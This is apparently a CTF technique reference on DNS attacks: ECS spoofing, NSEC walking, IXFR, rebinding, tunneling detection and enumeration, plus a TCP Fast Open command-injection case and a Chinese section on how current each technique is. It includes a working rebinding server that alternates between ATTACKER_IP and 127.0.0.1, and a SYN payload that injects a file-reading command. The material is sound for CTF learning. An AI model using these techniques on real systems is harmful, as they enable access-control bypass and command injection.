---
title: "CTF Misc - DNS Exploitation Techniques"
categories:
  - misc
  - web
  - forensics
topics:
  - "DNS"
  - "zone transfer"
  - "DNS tunnel"
  - "rebinding"
  - "ECS"
signals:
  - "dns"
  - "dig"
  - "nslookup"
  - "zone transfer"
  - "AXFR"
  - "rebinding"
  - "tunnel"
load_when: "题目涉及 DNS 记录、域传送、DNS 隧道、重绑定或流量分析。"
---
# CTF Misc - DNS Exploitation Techniques

> **适用版本**: dig/nslookup, Python dnspython, tshark
> **最后更新**: 2026-05-19

## Table of Contents
- [EDNS Client Subnet (ECS) Spoofing](#edns-client-subnet-ecs-spoofing)
- [DNSSEC NSEC Walking](#dnssec-nsec-walking)
- [Incremental Zone Transfer (IXFR)](#incremental-zone-transfer-ixfr)
- [DNS Rebinding](#dns-rebinding)
- [DNS Tunneling / Exfiltration](#dns-tunneling--exfiltration)
- [DNS Enumeration Quick Reference](#dns-enumeration-quick-reference)
- [DNS Round-Robin A Record Enumeration (EKOPARTY 2017)](#dns-round-robin-a-record-enumeration-ekoparty-2017)
- [DNS Maze Traversal (hxp CTF 2017)](#dns-maze-traversal-hxp-ctf-2017)
- [TCP Fast Open SYN-Payload Command Injection (Insomnihack 2019)](#tcp-fast-open-syn-payload-command-injection-insomnihack-2019)

---

## EDNS Client Subnet (ECS) Spoofing
**Pattern (DragoNflieS, Nullcon 2026):** DNS server returns different records based on client IP. Spoof source using ECS option.

```bash
# dig with ECS option
dig @52.59.124.14 -p 5053 flag.example.com TXT +subnet=10.13.37.1/24
```

```python
import dns.edns, dns.query, dns.message

q = dns.message.make_query("flag.example.com", "TXT", use_edns=True)
ecs = dns.edns.ECSOption("10.13.37.1", 24, 0)  # Internal network subnet
q.use_edns(0, 0, 8192, options=[ecs])
r = dns.query.udp(q, "target_ip", port=5053, timeout=1.5)
for rrset in r.answer:
    for rd in rrset:
        print(b"".join(rd.strings).decode())
```

**Key insight:** Try leet-speak subnets like `10.13.37.0/24` (1337), common internal ranges (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`).

## DNSSEC NSEC Walking
**Pattern (DiNoS, Nullcon 2026):** NSEC records in DNSSEC zones reveal all domain names by chaining to the next name.

```python
import subprocess, re

def walk_nsec(server, port, base_domain):
    """Walk NSEC chain to enumerate entire zone."""
    current = base_domain
    visited = set()
    records = []
    while current not in visited:
        visited.add(current)
        out = subprocess.check_output(
            ["dig", f"@{server}", "-p", str(port), "ANY", current, "+dnssec"],
            text=True)
        # Extract TXT records
        for m in re.finditer(r'TXT\s+"([^"]*)"', out):
            records.append((current, m.group(1)))
        # Follow NSEC chain
        m = re.search(r'NSEC\s+(\S+)', out)
        if m:
            current = m.group(1).rstrip('.')
        else:
            break
    return records
```

## Incremental Zone Transfer (IXFR)
**Pattern (Zoney, Nullcon 2026):** When AXFR is blocked, IXFR from old serial reveals zone update history including deleted records.

```bash
# AXFR blocked? Try IXFR from serial 0
dig @server -p 5054 flag.example.com IXFR=0
# Look for historical TXT records in the diff output
```

**IXFR output format:** The diff shows pairs of SOA records bracketing additions/deletions. Records between the old SOA and new SOA were removed; records after new SOA were added. Deleted TXT records often contain flag fragments.

---

## DNS Rebinding

**Pattern:** Bypass same-origin or IP-based access controls by making a DNS name resolve to different IPs over time.

**How it works:**
1. Attacker controls DNS for `evil.com` with very low TTL (e.g., 1 second)
2. First resolution: `evil.com` -> attacker's IP (serves malicious JS)
3. Second resolution: `evil.com` -> `127.0.0.1` (or internal IP)
4. Browser's same-origin policy allows JS on `evil.com` to access the new IP

```python
# Simple DNS rebinding server (Python + dnslib)
from dnslib import DNSRecord, RR, A
from dnslib.server import DNSServer, BaseResolver

class RebindResolver(BaseResolver):
    def __init__(self):
        self.count = {}

    def resolve(self, request, handler):
        qname = str(request.q.qname)
        self.count[qname] = self.count.get(qname, 0) + 1
        reply = request.reply()

        if self.count[qname] % 2 == 1:
            reply.add_answer(RR(qname, rdata=A("ATTACKER_IP"), ttl=1))
        else:
            reply.add_answer(RR(qname, rdata=A("127.0.0.1"), ttl=1))
        return reply
```

**Tools:** [rbndr.us](http://rbndr.us/) for quick rebinding without custom DNS, [singularity](https://github.com/nccgroup/singularity) for automated attacks.

---

## DNS Tunneling / Exfiltration

**Pattern:** Data exfiltrated via DNS queries (subdomains) or responses (TXT records).

**Detection in PCAPs:**
```bash
# Extract DNS queries from pcap
tshark -r capture.pcap -Y "dns.qry.type == 1" \
    -T fields -e dns.qry.name | sort -u

# Look for encoded subdomains (hex, base32, base64url)
tshark -r capture.pcap -Y "dns.qry.name contains '.evil.com'" \
    -T fields -e dns.qry.name
```

**Decoding exfiltrated data:**
```python
import base64

# Subdomain-based exfil: data.chunk1.evil.com, data.chunk2.evil.com
queries = [...]  # extracted DNS query names
chunks = [q.split('.')[0] for q in queries if q.endswith('.evil.com')]
decoded = base64.b32decode(''.join(chunks).upper() + '====')
print(decoded)
```

**DNS-based C2 in PCAPs:**
```bash
tshark -r capture.pcap -Y "dns.qry.type == 16" \
    -T fields -e dns.qry.name -e dns.txt
```

---

## DNS Round-Robin A Record Enumeration (EKOPARTY 2017)

**Pattern:** Domain configured with many rotating A records pointing to different backend IPs. Only some serve the relevant HTTP content. Query repeatedly to collect all IPs, then scan and make direct virtual-host requests.

```bash
# Get all A records (query multiple times for round-robin)
for i in $(seq 1 100); do dig +short target.com A; done | sort -u > ips.txt

# Scan each IP for open port 80 and request with correct Host header
while read ip; do
    response=$(curl -s -m 3 -H "Host: target.com" "http://$ip/")
    if echo "$response" | grep -q "flag"; then
        echo "Found on $ip"
        echo "$response"
    fi
done < ips.txt
```

**Key insight:** DNS round-robin with heterogeneous backends can hide content across many IPs. A single DNS query may not return all records — query repeatedly (50-100 times) and deduplicate to exhaust the record set. Then make direct virtual-host requests (`-H "Host: target.com"`) to each IP for complete coverage.

---

## DNS Maze Traversal (hxp CTF 2017)

A maze encoded as DNS records: each UUID subdomain is a position, `dig -t txt` gives hints, CNAME records for directional subdomains give neighboring positions:

```python
import dns.resolver
def get_neighbors(uuid, domain):
    neighbors = {}
    for direction in ['up', 'down', 'left', 'right']:
        try:
            answer = dns.resolver.resolve(f'{direction}.{uuid}.{domain}', 'CNAME')
            neighbors[direction] = str(answer[0]).split('.')[0]
        except: pass
    return neighbors

# BFS to find exit
from collections import deque
queue = deque([(start_uuid, [start_uuid])])
visited = {start_uuid}
while queue:
    current, path = queue.popleft()
    txt = dns.resolver.resolve(f'{current}.{domain}', 'TXT')
    if 'flag' in str(txt[0]):
        print(f"Found flag at {current}: {txt[0]}")
        break
    for direction, next_uuid in get_neighbors(current, domain).items():
        if next_uuid not in visited:
            visited.add(next_uuid)
            queue.append((next_uuid, path + [next_uuid]))
```

**Key insight:** DNS records can encode arbitrary graph structures. Each node is a subdomain (UUID), edges are CNAME records at directional subdomains (up/down/left/right.UUID.domain), and node data is in TXT records. Standard graph search (BFS/DFS) solves these. Cache aggressively — DNS round-trip times dominate runtime. Use `dns.resolver` (dnspython) rather than subprocess `dig` calls for performance.

---

## DNS Enumeration Quick Reference

```bash
# Standard zone transfer attempt
dig @ns.target.com target.com AXFR

# Brute-force subdomains
for sub in $(cat wordlist.txt); do
    dig +short "$sub.target.com" && echo "$sub"
done

# Reverse DNS sweep
for i in $(seq 1 254); do
    dig +short -x 10.0.0.$i
done

# Check for wildcard DNS
dig randomnonexistent.target.com
```

---

## TCP Fast Open SYN-Payload Command Injection (Insomnihack 2019)

**Pattern:** A service uses TCP Fast Open (RFC 7413) and processes up to ~1460 bytes of *data carried in the initial SYN packet*, before the three-way handshake completes. If the handler passes those bytes to a command interpreter, you can invoke commands without ever establishing a full connection — ports that appear closed/filtered to standard TCP scans respond only to SYN+data. A common CTF hint for this technique is any mention of "RFC 741x", "fast open", or "knock with data".

```python
# Linux kernel: enable client-side TFO: sysctl -w net.ipv4.tcp_fastopen=5
# Python sockets support TFO via MSG_FASTOPEN on the first sendto().
import socket
MSG_FASTOPEN = 0x20000000

def tfo_send(host, port, payload: bytes, timeout=3.0):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    s.sendto(payload, MSG_FASTOPEN, (host, port))
    try:
        return s.recv(65536)
    finally:
        s.close()

# Scapy variant: raw SYN with payload (no kernel TFO cookie needed for testing)
# from scapy.all import IP, TCP, send
# send(IP(dst=host)/TCP(dport=port, flags='S', seq=1)/b'SyN ls -la')

print(tfo_send('10.13.37.99', 3737, b'SyN cat ./secret/me/not/flag.txt'))
```

**Key insight:** Classic port scans (`nmap -sS`, `nc -vz`) don't carry SYN data, so TFO-only services look silent. When a challenge hints at RFC 7413 or "knock with data", send the payload *inside* the SYN (either via `MSG_FASTOPEN` or a crafted Scapy packet) and watch for a response. The prefix ("SyN" here) is often the service's auth token since it's visible in the first 3-4 bytes of any sniffed SYN.

**References:** Insomnihack 2019 — Net1, writeups 13988, 13989, 13990

## 时效性与失效分层

- **分层口径**：L1 规范/算法层（RFC 7871 ECS、DNSSEC 链、AXFR/IXFR 语义是否仍成立）｜L2 实现/库层（BIND 工具版本、dnspython 2.x 的 API、tshark 字段）｜L3 工具/环境层（容器里有没有 dnsutils、内核 TFO 开关、DoH 让明文查询消失）｜L4 题型/出题层（是自建权威服务器还是公网真实域名）；越靠 RFC 越稳定，越靠容器镜像越容易被一次基础镜像换掉。
- **L1｜EDNS Client Subnet（RFC 7871）**：仍然成立。服务器按客户端子网返回不同记录是协议允许的行为，解析器与服务器也都可以合法忽略 ECS；`dig +subnet=10.13.37.1/24` 在 BIND 9.18/9.20 稳定分支上照旧，判据是同一域名换子网后 A/TXT 是否变化，不变化说明服务器不采信 ECS 而不是选项写错。
- **L1｜DNSSEC NSEC walking**：窗口收窄。RFC 8482（2019）允许服务器对 `ANY` 只回最小应答，正文脚本里的 `dig ANY ... +dnssec` 在真实 DNS 上常常只拿到 HINFO；另外用 NSEC3（RFC 5155）签名的区无法直接按链遍历，只能离线破解哈希。判据是先单发一条 `dig +dnssec NSEC`，看有没有可跟随的 next name。
- **L1｜IXFR=0 取历史记录**：条件可用。它要求服务器 `allow-transfer` 放行且保留 journal，托管 DNS 基本不提供，自建 BIND 9.18 的默认策略也常直接拒；判据是 `dig IXFR=0` 返回 `Transfer failed` 还是正常的 SOA 差值块，前者说明这条路在本题环境不存在。
- **L1｜DNS rebinding**：条件可用。机制（TTL 1 秒 + 双 IP 轮换）没变，但浏览器侧多了两道路障：Secure DNS/DoH 把解析交给公共解析器（权威仍会被查，但中间缓存与 TTL 下限会拉长窗口），Chrome 一直在推进对"公网页面直连 127.0.0.1"的授权限制；2024 年后这类题多用题目自带的 headless 浏览器，而不是选手本机浏览器。
- **L2｜dnspython 2.x 的 API**：窗口收窄。2.0（2021）删掉了 `dns.resolver.query()`，正文用的 `resolve()` 才是 2.x 写法；2.6/2.7（2024）仍保留 `resolve()`、`dns.edns.ECSOption` 与 `dns.query.udp(..., timeout=float)`，从老 writeup 抄来的 `resolver.query` 一律要改，否则第一步就 AttributeError。
- **L3｜容器里的 dig 工具链**：条件可用。精简镜像常只有 busybox 的 `nslookup`，不支持 AXFR/IXFR、`+subnet`、`+dnssec` 这些选项；Debian 12 要装 `bind9-dnsutils`（9.18.x），Alpine 要装 `bind-tools`。判据是 `dig -v` 能否打印版本，打不出来就说明手上不是完整版 dig。
- **L3｜TCP Fast Open（RFC 7413）**：窗口收窄。RFC 9293（2022-08）取代 RFC 793 成为 TCP 标准时并没有把 TFO 并进主线，它仍是独立扩展；客户端要 `sysctl -w net.ipv4.tcp_fastopen=5`（bit 0 与 bit 2），容器默认常是 1（只请求 cookie），Python 的 `sendto(..., MSG_FASTOPEN, ...)` 在 6.x 内核上仍可用，但 SYN 带数据还要求服务端也开。
- **L3｜tshark 过滤与字段导出**：仍然成立。Wireshark 4.2（2023-11）与 4.4（2024）仍支持 `-Y "dns.qry.type == 1"` 与 `-T fields -e dns.qry.name`；真正会变的不是语法而是抓包本身——DoH/DoT 把查询搬进 443/853 后明文 DNS 直接消失，先按端口判断是不是加密 DNS，再决定要不要解 TLS。
- **L4｜题型**：仍然成立。2026 年初 Nullcon 那批 ECS/NSEC/IXFR 题（正文三个例子）说明 DNS 题在 2023 年后集中在"自建权威服务器 + 非标准端口 + 协议细节"，公网真实域名上的 AXFR 题基本绝迹，跑题前先 `dig @host -p port` 直连，别走系统解析器。
- **验证**：`dig -v` 确认工具链完整，`dig @host -p port ANY flag.example TXT +dnssec` 与 `dig @host -p port flag.example IXFR=0` 各跑一次，看应答里有没有 NSEC 链与 SOA 差值；再用 `tshark -r x.pcap -Y "dns" -T fields -e dns.qry.name` 导出一次查询名，四条都通才说明本文的 ECS/NSEC/IXFR/抓包路径在当前环境可用。

